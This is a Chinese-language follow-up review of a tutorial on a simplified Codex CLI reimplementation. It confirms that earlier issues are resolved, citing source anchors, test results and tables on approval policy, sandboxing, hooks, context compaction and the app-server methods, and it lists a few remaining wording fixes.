- 把 hook 拦截、execpolicy forbidden、审批 denied、网络 blocked、沙箱 denied write、未知工具、坏参数、处理器异常的输出前缀与 blockedBy 字段汇总成表，便于面试时按 output 前缀定位拦截层（ch29 已开了头，可扩展为附录）。

### O2. 补充摘要自身 token 占下一轮预算的说明

- tokens.ts estimateItemTokens 对 item.text/output/arguments/command/summary/changes 计数，但压缩后摘要是否重入下一轮预算、reserve 6400 与 autoCompactAt 115200 的扣除关系，可在 ch10/ch11 补一段口径说明。

### O3. 补真实 v2 app-server 方法清单与 mini 方法面差距表

- 对照真实 message_processor/thread_processor/turn_processor 的方法面，列出 mini 已保留（thread/start、turn/start、interrupt、compact、fork、resume）与省略的方法（搜索、文件、MCP、协作、审批回传），作为附录表。

### O4. Hooks 外部进程化后的超时与失败策略对照表

- ch21 已讲 blocked 短路、modified 值覆盖、additionalContext 拼接；可补一列对照：真实 hook 外部进程超时、stderr、退出码失败时的行为，与 mini 内置命令行为的差异。

### O5. Rollout 后台 writer / ordinal 序号 / 图片信封差距并入附录表

- ch05 explain 已讲后台任务、writer lock、ordinal、信封与压缩落盘的省略；可把这些与真实 recorder.rs 锚点整理成一张「持久化层教学简化对照表」，便于求职速记。

---

## 附：本次核验的源码与快照清单

- 章节 JSON：ch01、ch03、ch04、ch05、ch07、ch11、ch12、ch13、ch14、ch16、ch17、ch18、ch19、ch20、ch22、ch25、ch26、ch29、ch30、ch31（另抽读 ch06/08/09/10/15/21/23/24/27/28 相关条目）。
- mini 源码：loop.ts、thread_manager.ts、approval.ts、runtime.ts、compact.ts、context.ts、thread.ts、network.ts、sandbox.ts、shell.ts、mcp.ts、hooks.ts、agents.ts、execpolicy.ts、protocol.ts、tools.ts、tool_router.ts、tokens.ts、approval_types.ts、app_server.ts。
- 快照：03、11、13、16、18、19、20、22、25、26、29、30。
- 真实源码只读核验：protocol.rs Op/EventMsg 锚点、regular.rs run/sample、approvals.rs 检查/请求/挂起锚点、sandboxing/manager.rs get_platform_sandbox、network-policy-types/lib.rs 枚举行号（:38 为注释、:41 为 enum，与 ch18 引用一致，无偏差）。

---

## 第二轮复审（修订后）

> 复审口径：只读核验第一轮列出的 M1–M7、C1–C7 是否被修订闭合；实跑验收命令；抽读修订后 ch03/ch11/ch13/ch14/ch20/ch22/ch25/ch26/ch29/ch30，并对照 mini 源码与快照逐字段核查。本轮未修改任何代码、章节、讲义与快照，唯一写入为本报告追加段落。

### 复审判定（一句话）

**第一轮 7 条必须补（M1–M7）与 7 条应澄清（C1–C7）经章节、mini 源码、快照三方对照后全部闭合；本轮未发现新的必须补级矛盾，残留 2 条应澄清（R1/R2）与 2 条可选（R3/R4），材料已可支撑一轮机制级面试。**

### 验收命令实测（2026-12-25）

- `node demos/run_all.mjs --check` → 快照 **32/32** match。
- `node --test tests/*.test.mjs` → tests **115** / pass **115** / fail **0**。
- `node scripts/check_chapters.mjs` → **35/35** 通过。
- `node --test tests/doc-consistency.test.mjs` → 10 pass（含模块计数 33 与 zip 校验）。
- zip 完整性：`Codex_CLI教程_源码.zip` 共 **162** 条目，可正常打开解压。
- 模块计数：磁盘 `mini_codex/` 非 index 的 `.ts` 共 **33** 个，与快照 30 `moduleCount=33`、ch30/ch31/prelude_01/prelude_04/OUTLINE.md 全部一致。

### M1–M7 闭合判定

| 编号 | 判定 | 章节证据 | 源码 / 快照证据 |
|---|---|---|---|
| M1 execpolicy 未命中兜底口径矛盾 | **闭合** | ch29 points 11、terms 16、explain 27/28/29、verify 全改为「未命中兜底 prompt（升级审批）」；ch16 points 11/explain 30/quiz 1 同口径 | 快照 29 `residualRisks[2]`：「execpolicy 未命中规则时兜底为 prompt（升级审批），而不是 allow……」；`execpolicy.ts:165` `if (!best) return { tokens, decision: 'prompt' }` |
| M2 Stop 钩子拦截是否改写终态 | **闭合** | ch03 points 10、explain、quiz 1 区分 UserPromptSubmit blocked→aborted 与 Stop blocked 仅发 error | `loop.ts:152–160`：UserPromptSubmit blocked 后 finishTurn(`aborted`) 并 return；`loop.ts:285–290`：Stop blocked 仅 `events.emit('error', …)`，`:293` 仍用原 `status` finishTurn，不改写终态 |
| M3 Loop 顺序 await / 审批挂起阻塞 / executeBatch 未接入 loop | **闭合** | ch13 points 11/12、terms 17、explain 28/29/31 写明 for 循环逐个 await、审批 Promise 未决阻塞同轮后续调用、executeBatch 独立未接入 loop | `loop.ts:256` for-await `executeToolCall`；`tool_router.ts:89–101` executeBatch 用 Promise.all，仅路由层独立能力 |
| M4 压缩配对完整性 / pending 保护归属 / 旧摘要时效 | **闭合** | ch11 points 11/12/13、terms 19、explain 28/30/31、quiz 1/2/3 写明数组切片折叠、无配对校验、可留孤立结果；pending 保护归真实实现、mini 不识别挂起；并集去重、无时效淘汰 | `compact.ts:131–156` 现场复核：候选折叠只按切片取尾 N 条，无 pending 守卫、无旧项时效淘汰 |
| M5 on-failure「失败再升级」mini 未实现 | **闭合** | ch20 points 10、explain 28 明确 mini `approval.ts:59–60` on-failure→auto，「先执行、失败或越权再升级」是真实 codex 语义，mini loop/guardedRouter 未接回环 | `approval.ts:59–60` `case 'on-failure': return 'auto'`，现场复核一致；快照 20 modeTable on-failure 行 auto、scenarioC decidedBy=policy |
| M6 app-server 缺 inbound 审批回传方法 | **闭合** | ch26 points 13、terms 18、explain 28/30/31、quiz 3 写明方法面无审批 resolve、`capabilities.approvals=true` 仅能力宣告、审批决定走内部 ThreadManager.submit(approval_decision) | 快照 26 方法面仅 initialize / thread/start / thread/list / thread/resume / thread/fork / turn/start / turn/interrupt / thread/compact，无任何审批回传方法；`app_server.ts` 方法面复核一致 |
| M7 apply_patch 未接 PatchApproval 门禁 | **闭合** | ch14 points 12/terms 18、ch20 points 13/explain 31、ch22 points 12/terms 19 写明补丁仅 checkWrite、MCP 直接 callTool、execpolicy 只对 shell | `tool_router.ts:110–127` 补丁处理器只调 `checkWriteFor`，无 `ctx.requestApproval`；`mcp.ts:227` 直接 `client.callTool`；`runtime.ts:191` guardedRouter 仅 `call.name==='shell'` 走 execpolicy |

### C1–C7 闭合判定

| 编号 | 判定 | 章节证据 | 源码 / 快照证据 |
|---|---|---|---|
| C1 execpolicy 只对 shell 生效 | **闭合** | ch16 points 12、terms 16；ch20 points 13 | `runtime.ts:191` 判定 `call.name === 'shell'` 才进 `decideCommand`；apply_patch、MCP、读文件均不走 |
| C2 MCP 处理器跳过审批门禁 | **闭合** | ch22 points 12、terms 19 | `mcp.ts:224–237` 处理器直接 `client.callTool`，无 requestApproval、无 execpolicy |
| C3 消息板只 append / wait 不阻塞 / 无 running 消费子代理 | **闭合** | ch25 points 12、terms 19、explain 28/30、quiz 3 | `agents.ts:114–119` spawn 内 await submit 到 done；`:124–127` wait 直接返回 record 快照；`:131–136` sendMessage 仅 push；快照 25 `acceptedByDone=false` |
| C4 配置分层到运行时线程的热更新边界 | **闭合** | ch19 points 13、terms 16 写明 createMiniCodex 加载后固定、会话内不热更新，改配置需重建 runtime | `config.ts` loadConfig 在 runtime 构造期一次性合并，活跃线程不回读配置 |
| C5 mini checkRead 读边界宽松 | **闭合** | ch17 points 11 | `sandbox.ts:70` `systemRoots = ['/etc', '/usr', '/bin', '/lib', '/tmp', '/proc']`，:71 命中即放行，与章节列举逐项一致 |
| C6 executeBatch 轨迹 order 回填假设 | **闭合** | ch13 explain 28/31 注明序号回填基于就绪序与索引假设，真实 parallel.rs 按输出顺序回填 | 快照 13 trace：call_002 order 0、call_003 order 1、call_001 order 2，按就绪序而非调用序回填 |
| C7 二次压缩旧决策并集无时效淘汰 | **闭合** | ch11 points 12、explain 29、quiz 2 | `compact.ts:141` `mergeSummaries(oldSummary, nextSummary)` 字符串并集去重，无按时间淘汰分支 |

### 锚点与计数复核

- 真实源码锚点逐行落位正确：`openai_models.rs:411`=95（有效窗口比例）、`network_approval.rs:77`=`struct NetworkApprovalProxy`、`command_runner.rs:346`=`match timeout(`、`hook_runtime.rs:218`=`run_pre_tool_use_hooks`、`protocol.rs:703`=`pub enum Op`、`turn.rs:297`=`run_turn`、`parser.rs:37–45` 九个标记常量（Begin/End/Add/Delete/Update/MoveTo/EOF/ChangeContext/EmptyChangeContext）。
- ch14 五→九常量、ch10 :410→:411 已按修订落位；ch30 锚点 protocol.rs:703、turn.rs:297 已更新；ch18/ch21 修正锚点（network_approval.rs:77、command_runner.rs:346、hook_runtime.rs:218）复核无误。

### 新发现问题（分级）

#### 必须补：无

#### 应该澄清

- **R1（ch20 terms 16，词条归属混写）**：`AskForApproval` 词条把真实枚举（`protocol.rs:1175` OnRequest 带 `#[serde(alias = "on-failure")]`、`:1185` Granular）与 mini 类型（`approval_types.ts:11` = `untrusted | on-failure | on-request | never`，无 granular、on-failure 独立分支→auto）并列陈述，未标 mini/real 归属。只背词条的候选人可能答「on-failure ≈ on-request = ask」，与快照 20 modeTable 的 on-failure=auto 冲突。points 10/explain 28/31 已澄清，建议词条拆成「真实枚举」与「mini 四值」两段。
- **R2（ch11 points 13，挂起保护归属限定不完整）**：points 13 首句「结果尚未回填的挂起工具调用受保留规则保护，不会在有未完成结果时被折叠」未加「真实实现中」限定，与 terms 19 / explain 30 / quiz 37「教学压缩器不识别挂起状态」存在归属歧义。建议 points 13 照搬 points 11 写法，把配对保留与 pending 保护明确归到真实实现。

#### 可选

- **R3**：`approval.ts:3` 头注释枚举仍列 `granular`，与 `approval_types.ts:11` 的类型定义不符（注释层，非讲义面），建议同步删去。
- **R4**：第一轮 O1–O5（四类错误文案前缀速查表、摘要 token 预算口径、v2 方法面差距表、Hooks 外部进程化对照表、rollout writer/ordinal/信封差距表）本轮未见落地，仍属锦上添花，不阻塞机制级面试。

### 复审后最易被挑刺的 5 节（更新）

1. **ch20 审批策略**：on-failure 的 mini/real 双语义仍是高频追问点；R1 词条未拆前，候选人只背词条最容易在面试中答反。
2. **ch11 压缩配对与挂起保护**：points 层归属限定不完整（R2），被追问「mini 压缩时 pending 调用怎么投影」时需主动区分教学简化与真实规则。
3. **ch26 app-server 审批回传**：已写明无 inbound 审批方法，但真实 v2 ExecApproval/PatchApproval 链路对照表仍薄，被追问 RPC 时序时只能讲到 mini 面。
4. **ch25 多代理消息板**：sendMessage 仅 append、wait 不阻塞已讲清，但「mini 中不存在 running 且可消费消息的子代理」这一反直觉点建议在 terms 再强化。
5. **ch16/ch20 审批门禁边界**：apply_patch、MCP 免审批是教学省略，面试需主动区分 mini 简化与真实 PatchApproval，避免被当成设计遗漏。

### 复审结论

M1–M7、C1–C7 全部闭合，未发现新增必须补级矛盾；残留 R1/R2 两处词条/措辞层澄清，R3/R4 为可选。教程当前材料足以支撑一轮机制级面试，按 R1/R2 补完词条归属后可进入下一轮双智能体循环评审。
